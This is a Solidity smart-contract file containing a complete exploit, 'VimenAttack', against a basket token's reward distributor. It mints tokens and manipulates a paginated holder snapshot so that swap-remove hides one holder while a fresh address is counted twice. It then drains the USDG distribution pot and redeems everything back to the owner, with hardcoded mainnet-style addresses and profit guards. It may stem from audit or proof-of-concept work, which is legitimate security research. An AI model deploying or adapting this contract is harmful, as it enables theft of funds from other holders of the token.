// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IBasketV is IERC20V {
    function mint(uint256 basketAmount, address to) external;
    function redeem(uint256 basketAmount, address to) external;
    function getRequiredUnits(uint256 basketAmount) external view returns (address[] memory tokens, uint256[] memory amounts);
    function holderCount() external view returns (uint256);
    function holderAt(uint256) external view returns (address);
    function holderRegistry() external view returns (address[] memory);
}

interface IDistributorV {
    function startCycle() external;
    function snapshotBatch(uint256 count) external;
    function distributeBatch(uint256 count) external;
    function canStart() external view returns (bool);
    function phase() external view returns (uint8);
    function pot() external view returns (uint256);
    function eligible() external view returns (uint256);
    function snapshotSize() external view returns (uint256);
}

/// @notice Fresh holder address used by the paginated-snapshot double count.
contract VimenHolder {
    address public immutable controller;

    constructor() {
        controller = msg.sender;
    }

    modifier onlyController() {
        require(msg.sender == controller, "not controller");
        _;
    }

    function redeemAndForward(IBasketV basket, address to) external onlyController {
        uint256 b = basket.balanceOf(address(this));
        if (b > 0) basket.redeem(b, to);
    }

    function sweepToken(IERC20V token, address to) external onlyController {
        uint256 b = token.balanceOf(address(this));
        if (b > 0) require(token.transfer(to, b), "transfer failed");
    }
}

/// @notice EX-76 attack: mints 3 net VMAG (A≈2, L=1), snapshots H and A, moves A's
/// whole balance to fresh B so swap-remove hides L behind cursor and B is counted
/// again; distributes, then redeems B and L back to constituents and returns USDG.
/// All calls are permissionless; only the external trigger (rebalance sweep that
/// raises distributor pot) is agent-gated. Guarded by minPot / minProfit.
contract VimenAttack {
    address public immutable owner;
    IBasketV public constant VMAG = IBasketV(0x39b3B771D6fAbF4eFD775Ae090AfDdf14f82520F);
    IDistributorV public constant DIST = IDistributorV(0x6B67aa113f9668F926FFE1AcD63E25F32B80Ee93);
    IERC20V public constant USDG = IERC20V(0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168);
    address public constant H = 0x0a130D1b00aeCb498ad85dA19f60943cA62d0437;

    VimenHolder public immutable L;
    VimenHolder public immutable B;

    error NotOwner();
    error RegistryChanged();
    error CannotStart();
    error PotBelowMin();
    error PullFailed();
    error TransferFailed();
    error LowNet();
    error ProfitBelowMin();

    constructor() {
        owner = msg.sender;
        L = new VimenHolder();
        B = new VimenHolder();
    }

    /// @notice gross needed so net minted >= 3e18 at 30 bps fee (matches fork PoC)
    function grossFor3Net() public pure returns (uint256) {
        return 3009027081243731194;
    }

    function attack(uint256 minProfitUsdg, uint256 minPotUsdg)
        external
        returns (uint256 profitUsdg, uint256 mintedNet)
    {
        require(msg.sender == owner, "not owner");
        require(block.chainid == 4663, "wrong chain");
        require(VMAG.holderCount() == 1 && VMAG.holderAt(0) == H, "holder registry changed");
        require(DIST.canStart(), "cannot start");
        require(USDG.balanceOf(address(DIST)) >= minPotUsdg, "pot below min");

        uint256 gross = grossFor3Net();
        (address[] memory toks, uint256[] memory amts) = VMAG.getRequiredUnits(gross);
        for (uint256 i = 0; i < toks.length; i++) {
            if (!IERC20V(toks[i]).transferFrom(msg.sender, address(this), amts[i])) revert PullFailed();
            IERC20V(toks[i]).approve(address(VMAG), 0);
            IERC20V(toks[i]).approve(address(VMAG), amts[i]);
        }

        VMAG.mint(gross, address(this));
        mintedNet = VMAG.balanceOf(address(this));
        if (mintedNet <= 2e18) revert LowNet();

        // L's 1 VMAG is appended last in the holder registry
        if (!VMAG.transfer(address(L), 1e18)) revert TransferFailed();
        uint256 aBal = mintedNet - 1e18;

        DIST.startCycle();
        DIST.snapshotBatch(1); // H
        DIST.snapshotBatch(1); // A (= this), records aBal

        // A -> fresh B: swap-remove pulls L behind cursor; B appended & snapshotted
        if (!VMAG.transfer(address(B), aBal)) revert TransferFailed();
        DIST.snapshotBatch(1); // B counted again; L missed
        DIST.distributeBatch(10);

        B.sweepToken(USDG, address(this));
        profitUsdg = USDG.balanceOf(address(this));
        if (profitUsdg < minProfitUsdg) revert ProfitBelowMin();

        // redeem B+L and return all constituents to owner
        B.redeemAndForward(VMAG, owner);
        L.redeemAndForward(VMAG, owner);
        uint256 dust = VMAG.balanceOf(address(this));
        if (dust > 0) VMAG.redeem(dust, owner);

        if (!USDG.transfer(owner, profitUsdg)) revert TransferFailed();
    }
}
